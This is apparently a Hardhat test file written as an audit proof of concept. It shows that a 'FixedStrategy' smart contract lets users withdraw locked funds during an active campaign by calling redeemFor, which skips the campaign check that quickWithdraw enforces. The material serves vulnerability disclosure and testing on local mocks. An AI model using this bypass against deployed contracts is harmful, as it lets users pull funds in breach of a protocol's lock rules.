import { expect } from "chai";
import { ethers, upgrades, network } from "hardhat";
import { time } from "@nomicfoundation/hardhat-network-helpers";

describe("FixedStrategy Campaign Bypass PoC", function () {
  let assetToken: any;
  let shareToken: any;
  let fixedStrategy: any;
  let owner: any;
  let user: any;

  beforeEach(async function () {
    [owner, user] = await ethers.getSigners();

    const MockERC20 = await ethers.getContractFactory("MockERC20");
    assetToken = await MockERC20.deploy("Mock Asset", "mAsset");
    await assetToken.waitForDeployment();
    await assetToken.mint(owner.address, ethers.parseEther("1000"));

    const MToken = await ethers.getContractFactory("MToken");
    shareToken = await upgrades.deployProxy(MToken, [owner.address, "Mind Token", "MTKN"], { kind: "transparent" });
    await shareToken.waitForDeployment();

    const FixedStrategy = await ethers.getContractFactory("FixedStrategy");
    fixedStrategy = await upgrades.deployProxy(FixedStrategy, [
      owner.address, 
      await assetToken.getAddress(), 
      await shareToken.getAddress(), 
      0
    ], { kind: "transparent" });
    await fixedStrategy.waitForDeployment();

    const STRATEGY_ROLE = ethers.keccak256(ethers.toUtf8Bytes("STRATEGY"));
    await shareToken.grantRole(STRATEGY_ROLE, await fixedStrategy.getAddress());

    await fixedStrategy.setup(1000, ethers.MaxUint256, ethers.MaxUint256, ethers.MaxUint256);

    await assetToken.transfer(user.address, ethers.parseEther("100"));
    await assetToken.connect(user).approve(await fixedStrategy.getAddress(), ethers.MaxUint256);
  });

  it("Should allow withdraw via redeemFor even when campaign is ACTIVE", async function () {
    // --- STEP 1: Campaign 1 is ACTIVE (Deposit allowed) ---
    let currentTime = await time.latest();
    await fixedStrategy.setCampaignParam(currentTime + 10000, 0); 

    // User deposits 10 tokens
    await fixedStrategy.connect(user).deposit(ethers.parseEther("10"));

    // --- STEP 2: Campaign 1 ENDS (Redeem request allowed) ---
    await time.increase(10001); 

    // User requests redeem
    await fixedStrategy.connect(user).requestRedeem(ethers.parseEther("10"));

    // --- STEP 3: Fast forward BLOCKS to pass the lock period ---
    // 1001 in hexadecimal is 0x3e9. We use hardhat_mine to advance blocks directly!
    await network.provider.send("hardhat_mine", ["0x3e9"]);

    // --- STEP 4: Campaign 2 STARTS (Withdrawals should be blocked) ---
    currentTime = await time.latest();
    await fixedStrategy.setCampaignParam(currentTime + 10000, 0);

    // Verify quickWithdraw is BLOCKED (As intended by the project)
    await expect(
      fixedStrategy.connect(user).quickWithdraw(ethers.parseEther("1"))
    ).to.be.revertedWithCustomError(fixedStrategy, "NoWithdrawDuringCampaign");

    // --- STEP 5: THE EXPLOIT ---
    const initialBalance = await assetToken.balanceOf(user.address);
    
    // User calls redeemFor (No Campaign check here!)
    await fixedStrategy.connect(user).redeemFor(user.address);
    
    const finalBalance = await assetToken.balanceOf(user.address);

    // Verify user got the funds back despite campaign being active
    expect(finalBalance).to.be.gt(initialBalance);
    console.log("🔥 EXPLOIT SUCCESSFUL: Bypassed campaign lock via redeemFor!");
  });
});
